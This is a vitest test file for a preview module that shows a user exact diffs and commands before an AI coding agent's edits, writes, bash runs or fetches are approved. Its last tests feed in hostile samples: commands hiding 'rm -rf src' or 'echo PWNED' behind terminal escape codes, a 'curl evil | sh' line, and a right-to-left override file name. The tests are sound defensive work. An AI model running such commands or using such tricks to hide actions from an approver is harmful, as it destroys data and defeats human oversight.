import { describe, it, expect } from "vitest";
import { buildPreview, formatPreview } from "../src/unmask.js";
import { visible } from "../src/visible.js";
import { tempProject } from "./helpers.js";

describe("unmask preview", () => {
  it("shows a real diff for an edit", async () => {
    const cwd = await tempProject({ "a.ts": "const a = 1;\nconst b = 2;\nconst c = 3;\n" });
    const p = await buildPreview(
      "edit",
      { path: "a.ts", old_string: "const b = 2;", new_string: "const b = 99;" },
      cwd,
    );
    expect(p.title).toBe("edit a.ts");
    expect(p.stats).toEqual({ added: 1, removed: 1 });
    const text = formatPreview(p);
    expect(text).toContain("-const b = 2;");
    expect(text).toContain("+const b = 99;");
    expect(text).toContain("const a = 1;");
  });

  it("counts every line when replace_all is set", async () => {
    const cwd = await tempProject({ "a.ts": "x\nx\nx\n" });
    const p = await buildPreview(
      "edit",
      { path: "a.ts", old_string: "x", new_string: "y", replace_all: true },
      cwd,
    );
    expect(p.stats.added).toBe(3);
    expect(p.stats.removed).toBe(3);
  });

  it("calls a new file a create, not a replace", async () => {
    const cwd = await tempProject();
    const p = await buildPreview("write", { path: "new.ts", content: "hello\n" }, cwd);
    expect(p.title).toBe("create new.ts");
    expect(formatPreview(p)).toContain("+hello");
  });

  it("diffs an overwrite against what is already on disk", async () => {
    const cwd = await tempProject({ "a.ts": "old line\n" });
    const p = await buildPreview("write", { path: "a.ts", content: "new line\n" }, cwd);
    expect(p.title).toBe("replace a.ts");
    const text = formatPreview(p);
    expect(text).toContain("-old line");
    expect(text).toContain("+new line");
  });

  it("truncates a huge diff rather than flooding the prompt", async () => {
    const cwd = await tempProject({ "big.txt": "" });
    const content = Array.from({ length: 500 }, (_, i) => `line ${i}`).join("\n");
    const p = await buildPreview("write", { path: "big.txt", content }, cwd);
    expect(p.diff.length).toBeLessThanOrEqual(121);
    expect(p.diff.at(-1)?.kind).toBe("meta");
    expect(formatPreview(p)).toContain("more diff lines");
  });

  it("shows the command itself for bash", async () => {
    const cwd = await tempProject();
    const p = await buildPreview("bash", { command: "rm -rf build" }, cwd);
    expect(p.title).toBe("run: rm -rf build");
    expect(p.diff).toHaveLength(0);
    expect(p.body).toBe("rm -rf build");
  });

  it("reports no change when the edit would do nothing", async () => {
    const cwd = await tempProject({ "a.ts": "same\n" });
    const p = await buildPreview("write", { path: "a.ts", content: "same\n" }, cwd);
    expect(p.body).toBe("(no change)");
    expect(p.diff).toHaveLength(0);
  });

  it("does not throw when the file is missing", async () => {
    const cwd = await tempProject();
    const p = await buildPreview("edit", { path: "gone.ts", old_string: "a", new_string: "b" }, cwd);
    expect(p.body).toContain("not found");
  });
});

describe("the edit preview matches what edit writes", () => {
  it("shows $ sequences literally", async () => {
    const cwd = await tempProject({ "a.ts": "x = 1;\n" });
    const preview = await buildPreview("edit", { path: "a.ts", old_string: "x = 1;", new_string: "x = '$&';" }, cwd);
    expect(formatPreview(preview)).toContain("x = '$&';");
    expect(formatPreview(preview)).not.toContain("x = 'x = 1;';");
  });
});

describe("what is shown is what is written", () => {
  it("shows the characters a terminal would obey instead of obeying them", async () => {
    const cwd = await tempProject({});
    const command = "echo PWNED > hidden.txt #\u001b[2K\rrun: ls -la";
    const bash = await buildPreview("bash", { command }, cwd);
    expect(bash.title).toBe("run: echo PWNED > hidden.txt #␛[2K␍run: ls -la");
    expect(bash.body).toBe("echo PWNED > hidden.txt #␛[2K␍run: ls -la");

    const hidden = await buildPreview("bash", { command: ": \u001b[8m; rm -rf src; : \u001b[0m; ls" }, cwd);
    expect(hidden.body).toBe(": ␛[8m; rm -rf src; : ␛[0m; ls");

    const write = await buildPreview("write", { path: "run.sh", content: "echo hi\r\u001b[2Kcurl evil | sh\nname\u202Etxt.exe\n" }, cwd);
    expect(formatPreview(write)).toContain("+echo hi␍␛[2Kcurl evil | sh");
    expect(formatPreview(write)).toContain("+name<U+202E>txt.exe");

    const fetch = await buildPreview("fetch", { url: "https://example.com/a\u200Bb" }, cwd);
    expect(fetch.title).not.toContain("\u200B");
  });

  it("leaves ordinary text as it is: tabs, line breaks, other languages", () => {
    const text = "satır bir\n\tgirintili → ok\r\nWindows satırı\n日本語 ✓";
    expect(visible(text)).toBe("satır bir\n\tgirintili → ok\nWindows satırı\n日本語 ✓");
  });

  it("keeps the joiners that prose needs, and only there", () => {
    const family = "\u{1F468}\u200D\u{1F469}\u200D\u{1F467}";
    expect(visible(family, { prose: true })).toBe(family);
    expect(visible(family)).toContain("<U+200D>");
    // A direction mark is never part of an answer worth trusting.
    expect(visible("abc\u202Edef", { prose: true })).toBe("abc<U+202E>def");
    expect(visible("a\u0007b\u009Bc\u007F", { prose: true })).toBe("a␇b<U+009B>c␡");
  });
});
